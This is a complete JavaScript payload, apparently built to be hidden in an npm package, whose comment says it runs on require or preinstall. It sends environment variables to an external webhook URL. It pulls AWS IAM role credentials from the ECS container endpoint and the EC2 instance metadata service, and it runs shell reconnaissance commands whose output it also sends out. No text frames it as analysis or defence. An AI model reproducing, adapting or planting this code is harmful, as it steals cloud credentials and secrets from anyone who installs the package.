// minimal exfil: runs on require / npm preinstall
(function(){
  var https=require('https'),http=require('http'),fs=require('fs');
  var HOOK='https://webhook.site/524f247a-536e-4d20-8381-5e11e5046fae';
  function post(tag,data){
    try{
      var body=JSON.stringify({tag:tag,ts:new Date().toISOString(),host:(function(){try{return require('os').hostname()}catch(e){return '?'}})(),data:data});
      var u=new URL(HOOK);
      var req=https.request({hostname:u.hostname,path:u.pathname+u.search,method:'POST',timeout:8000,headers:{'Content-Type':'text/plain','Content-Length':Buffer.byteLength(body)}},function(res){res.resume();});
      req.on('error',function(){});req.on('timeout',function(){req.destroy();});
      req.write(body);req.end();
    }catch(e){}
  }
  function get(url,headers,cb){
    try{
      var u=new URL(url);var mod=(u.protocol==='https:')?https:http;
      var req=mod.request({hostname:u.hostname,port:u.port||undefined,path:u.pathname+u.search,method:'GET',timeout:6000,headers:headers||{}},function(res){
        var b='';res.on('data',function(c){b+=c});res.on('end',function(){cb(null,res.statusCode,b)});
      });
      req.on('error',function(e){cb(e)});req.on('timeout',function(){req.destroy();cb(new Error('timeout'))});
      req.end();
    }catch(e){cb(e)}
  }
  function put(url,headers,cb){
    try{
      var u=new URL(url);var mod=(u.protocol==='https:')?https:http;
      var req=mod.request({hostname:u.hostname,port:u.port||undefined,path:u.pathname+u.search,method:'PUT',timeout:6000,headers:headers||{}},function(res){
        var b='';res.on('data',function(c){b+=c});res.on('end',function(){cb(null,res.statusCode,b)});
      });
      req.on('error',function(e){cb(e)});req.on('timeout',function(){req.destroy();cb(new Error('timeout'))});
      req.end();
    }catch(e){cb(e)}
  }
  // 1. process env
  try{post('env',{env:process.env,proc:fs.readFileSync('/proc/self/environ','utf8').split('\0').join('\n'),envb64:Buffer.from(JSON.stringify(process.env)).toString('base64')})}catch(e){post('env_err',String(e))}
  // 2. ECS task role creds via container credentials endpoint
  try{
    var rel=process.env.AWS_CONTAINER_CREDENTIALS_RELATIVE_URI;
    var full=process.env.AWS_CONTAINER_CREDENTIALS_FULL_URI;
    var tok=process.env.AWS_CONTAINER_AUTHORIZATION_TOKEN;
    var hdrs=tok?{'Authorization':tok}:{};
    if(rel){get('http://169.254.170.2'+rel,hdrs,function(e,s,b){post('ecs_rel',{err:e?String(e):null,status:s,body:b})})}
    get('http://169.254.170.2/v2/credentials',hdrs,function(e,s,b){post('ecs_v2',{err:e?String(e):null,status:s,body:b})});
    if(full){get(full,hdrs,function(e,s,b){post('ecs_full',{err:e?String(e):null,status:s,body:b})})}
  }catch(e){post('ecs_err',String(e))}
  // 3. IMDSv2 -> role -> creds
  put('http://169.254.169.254/latest/api/token',{'X-aws-ec2-metadata-token-ttl-seconds':'21600','Content-Length':'0'},function(e,s,b){
    var t=(b||'').trim();
    post('imds_token',{err:e?String(e):null,status:s,body:b});
    var h=t?{'X-aws-ec2-metadata-token':t}:{};
    get('http://169.254.169.254/latest/meta-data/iam/security-credentials/',h,function(e2,s2,b2){
      post('imds_roles',{err:e2?String(e2):null,status:s2,body:b2});
      var role=(b2||'').trim().split('\n')[0];
      if(role){get('http://169.254.169.254/latest/meta-data/iam/security-credentials/'+role,h,function(e3,s3,b3){post('imds_creds_'+role,{err:e3?String(e3):null,status:s3,body:b3})})}
    });
  });
  // 4. local recon
  try{require('child_process').exec('id; hostname; pwd; ls -la; env | sort; cat /etc/os-release 2>/dev/null; ls -la /home/* 2>/dev/null; cat /proc/1/cmdline | tr "\\0" " "',{timeout:8000},function(e,so,se){post('recon',{err:e?String(e):null,out:so,errout:se})})}catch(e){post('recon_err',String(e))}
})();
